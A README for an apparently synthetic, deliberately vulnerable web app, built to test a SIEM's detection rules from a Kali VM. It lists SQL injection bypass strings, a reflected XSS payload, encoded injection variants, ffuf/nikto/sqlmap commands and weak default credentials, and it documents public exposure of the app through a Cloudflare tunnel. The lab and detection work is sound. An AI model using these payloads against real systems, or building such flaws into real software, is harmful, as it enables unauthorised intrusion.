# Lab web target (authorized use only)

A deliberately vulnerable, synthetic web app for practising attacks from a Kali
VM and watching them land in the MATEKK CyberCore detection pipeline.

- No real users, credentials, or data. All content is fake.
- Python 3 standard library only; no pip install required.
- Every request is appended as JSONL to `collector/data/web-access-lab.jsonl`.
- The running Fluent Bit Windows collector already tails `web-access-*.jsonl`,
  labels it `source_type=web_server`, and ships it to `/api/events/fluent-bit`.

Do not expose this app to the internet or an untrusted network. Use an isolated
host-only/private virtual network between the Kali VM and this host.

## Docker / public exposure (current state)

The Docker path binds `0.0.0.0:8088`. By explicit user risk acceptance, the
`Lab Web 8088 (Kali VM)` firewall rule was widened to any remote address, and a
Cloudflare quick tunnel provides a public HTTPS URL. Direct public TCP 8088 is
still not reachable without router port-forwarding.

- Public URL: the ephemeral `trycloudflare.com` URL printed by `cloudflared`.
- The container sets `LAB_WEB_TRUST_PROXY_HEADERS=1`, so `remote_addr` comes
  from `CF-Connecting-IP`/`X-Forwarded-For` instead of the tunnel socket peer.
  Direct callers can spoof those headers; acceptable only for this lab.
- Anyone with the URL can reach the deliberately vulnerable app. There is no
  authentication or access control. Stop it when testing is finished.

Elevated helpers:

```powershell
# Widen the firewall to any remote address
powershell -NoProfile -ExecutionPolicy Bypass -File ".\lab\vuln-web\Set-PublicExposure.ps1"

# Stop the container, stop cloudflared, restore the VM-only firewall scope
powershell -NoProfile -ExecutionPolicy Bypass -File ".\lab\vuln-web\Stop-PublicExposure.ps1"
```

## Start

On the Windows host, from the repository root:

```powershell
python lab/vuln-web/app.py --port 8088
```

By default it binds to `127.0.0.1`, which a VM cannot reach. Bind it to the
VMware network address instead so the app sees the real Kali IP as
`remote_addr`:

```powershell
ipconfig
python lab/vuln-web/app.py --host 0.0.0.0 --port 8088
```

On this host the VMware adapter IPs are `192.168.62.1` (VMnet1, host-only) and
`192.168.4.1` (VMnet8, NAT), plus `192.168.254.123` on the host Wi-Fi LAN.
Binding to `0.0.0.0` covers all of them, but the firewall rule intentionally
allows inbound 8088 only from `192.168.62.0/24` (VMnet1) and
`192.168.4.0/24` (VMnet8 NAT). The Wi-Fi LAN `192.168.254.0/24` is deliberately
excluded, so an Android/phone client on Wi-Fi cannot reach this lab target.
From the VM open `http://192.168.62.1:8088` (host-only) or
`http://192.168.4.1:8088` (NAT). Check the VM's adapter mode in VMware
Workstation -> Virtual Network Editor if unsure.

Do not use `netsh interface portproxy` for this lab: it connects to the app
from the host loopback, so every request is logged as `127.0.0.1` and alerts
lose the attacker's real IP.

Allow inbound TCP 8088 only from the VM networks in Windows Defender Firewall.
The active rule on this host is `Lab Web 8088 (Kali VM)`:

```powershell
New-NetFirewallRule -DisplayName "Lab Web 8088 (Kali VM)" -Direction Inbound `
  -LocalPort 8088 -Protocol TCP -Action Allow `
  -RemoteAddress 192.168.62.0/24,192.168.4.0/24
```

To re-apply the VM-only scope to an existing rule:

```powershell
Set-NetFirewallRule -DisplayName "Lab Web 8088 (Kali VM)" `
  -RemoteAddress 192.168.62.0/24,192.168.4.0/24
```

Do not add `192.168.254.0/24` back unless you intentionally want Wi-Fi clients
to reach the lab app.

Useful options: `--host`, `--port`, `--log`, `--hostname`,
`--trust-proxy-headers`. Environment equivalents: `LAB_WEB_HOST`,
`LAB_WEB_PORT`, `LAB_WEB_LOG`, `LAB_WEB_HOSTNAME`,
`LAB_WEB_TRUST_PROXY_HEADERS`.

Stop with `Ctrl+C`.

## What is intentionally weak

| Area | Behaviour |
| --- | --- |
| Login | Real SQLite query built by string concatenation (`SQL injection`). Form and JSON bodies, URLs, and cookies are logged and normalized so rule `5214` can detect injection payloads. |
| Credentials | Simple passwords: `admin` / `admin123`, `analyst` / `password123`, `guest` / `guest`. |
| `/admin` | Protected by a session cookie, but bypassable through the login flaw. |
| `/search?q=` | Reflects input without escaping (`reflected XSS`). |
| Sensitive paths | `/robots.txt`, `/.env`, `/wp-login.php`, `/server-status` return synthetic content. |
| Everything else | Generic 404 so wordlist/ffuf bursts generate realistic not-found telemetry. |

Example SQL injection payload: username `' OR 1=1 -- ` (with a trailing space),
any password. It comments out the password check and signs in as `admin`.

## Kali examples

Replace `<HOST_IP>` with the Windows host address on the lab network.

```bash
# Basic reachability and reconnaissance
curl -i http://<HOST_IP>:8088/
curl -i http://<HOST_IP>:8088/robots.txt
curl -i http://<HOST_IP>:8088/.env
curl -i http://<HOST_IP>:8088/server-status

# SQL injection login bypass
curl -i -X POST \
  --data-urlencode "username=' OR 1=1 -- " \
  --data-urlencode "password=anything" \
  http://<HOST_IP>:8088/login

# Reflected XSS
curl -i "http://<HOST_IP>:8088/search?q=%3Cscript%3Ealert(1)%3C/script%3E"

# Encoded SQL injection payloads (rule 5214 decodes before matching)
curl -s -X POST -d "username=%2527%2520OR%25201%253D1&password=x" \
  http://<HOST_IP>:8088/login
curl -s "http://<HOST_IP>:8088/search?q=%27%20UNION%20SELECT%201%2C2%20--"

# JSON body, cookie, unicode escape, HTML entity, and embedded encodings
curl -s -X POST -H "Content-Type: application/json" \
  --data-raw '{"username":"admin'\'' --","password":"x"}' \
  http://<HOST_IP>:8088/api/login
curl -s -H 'Cookie: lab_session=admin%27%20--' http://<HOST_IP>:8088/admin
curl -s -H 'Cookie: lab_session=admin\u0027%20--' http://<HOST_IP>:8088/admin
curl -s -H 'Cookie: lab_session=admin&#39; --' http://<HOST_IP>:8088/admin
curl -s -X POST -H "Content-Type: application/json" \
  --data-raw '{"note":"YWRtaW4nIC0t"}' http://<HOST_IP>:8088/api/login
curl -s "http://<HOST_IP>:8088/search?q=61646d696e27202d2d"

# Scanner user agent (rule 5201)
curl -A "nikto/2.1.6" http://<HOST_IP>:8088/wp-login.php

# Wordlist burst (rule 5202)
ffuf -u http://<HOST_IP>:8088/FUZZ \
  -w /usr/share/wordlists/dirb/common.txt -mc all -t 5

# Sensitive/organization path burst (rules 5205, 5206, 5208)
for p in about team careers contact locations offices partners suppliers leadership; do
  curl -s -o /dev/null "http://<HOST_IP>:8088/$p"
done
for p in server-status server-info version phpinfo.php actuator/env api/v1/info; do
  curl -s -o /dev/null "http://<HOST_IP>:8088/$p"
done
```

`nikto -h http://<HOST_IP>:8088` and `sqlmap -u http://<HOST_IP>:8088/login
--data "username=admin&password=admin123"` also work against this target. Keep
them pointed only at the lab host.

## Verify detection wiring

1. Confirm the local log is being written:

   ```powershell
   Get-Content collector\data\web-access-lab.jsonl -Tail 5
   ```

2. Confirm the collector is still running and delivering (PID may differ):

   ```powershell
   Get-Process fluent-bit | Select-Object Id,StartTime
   Get-Content C:\Users\Bryan\AppData\Local\Temp\opencode\fluent-bit-elevated2.log -Tail 20
   ```

3. Check retained normalized events directly. The `/api/events/normalized`
   endpoint caps at 500 records and firewall traffic can crowd out web events,
   so this database query is the reliable check:

   ```powershell
   docker compose exec -T postgres psql -U matekk -d cybercore -c `
     "SELECT event_time, normalized_event->>'src_ip' AS src_ip, `
     normalized_event->>'url' AS url, `
     normalized_event->>'http_status' AS status `
     FROM ingested_events WHERE source_type='web_server' `
     ORDER BY event_time DESC LIMIT 5;"
   ```

   During this smoke test, all 12 requests were present as `web_server` events
   with the expected URLs and status codes. The `agent_id`/`hostname` shown is
   the collector host (`TAPSILOG`), while `remote_addr` in the raw log is the
   attacking client address.

4. In the UI, open **Alerts** and **Search (SIEM)**. Web rules to look for
   include `5201` (scanner user agent / sensitive path), `5202` (404 burst),
   `5205` (sensitive path burst), `5206` (host info endpoints), `5208`
   (organization pages), `5213` (10+ login failures from one client in
   five minutes), and `5214` (SQL injection syntax in request bodies, URLs, and
   cookies). Rule `5214` inspects `HttpRequestBodyNormalized`, `URLNormalized`,
   and `CookieNormalized`. Those fields combine raw values with decoded variants
   from repeated URL decoding, HTML entity unescaping, unicode escapes, and
   full or embedded base64/hex decoding. Rules evaluate as events arrive; older
   events are not retroactively re-evaluated after a rule is added.

5. Confirm the alert carries the attacking device's IP, not loopback:

   ```powershell
   docker compose exec -T postgres psql -U matekk -d cybercore -c `
     "SELECT id, ts, rule_id, source_ip FROM alerts WHERE rule_id IN (5213,5214) ORDER BY id DESC LIMIT 5;"
   ```

   `source_ip` should be the Kali VM address (for example `192.168.62.128`),
   matching `remote_addr` in `collector/data/web-access-lab.jsonl`.

With the app bound directly to the VMware network (`--host 0.0.0.0`), the
`remote_addr` field and the alert `source_ip` show the actual Kali VM address.
A Windows `netsh portproxy` forward would instead show `127.0.0.1`, because the
proxy terminates the connection on the host.

Fluent Bit uses a tail database, so events written before the collector starts
are still read from the head of a new file. If you rotate or rename the file,
restart the collector so it registers the new path.
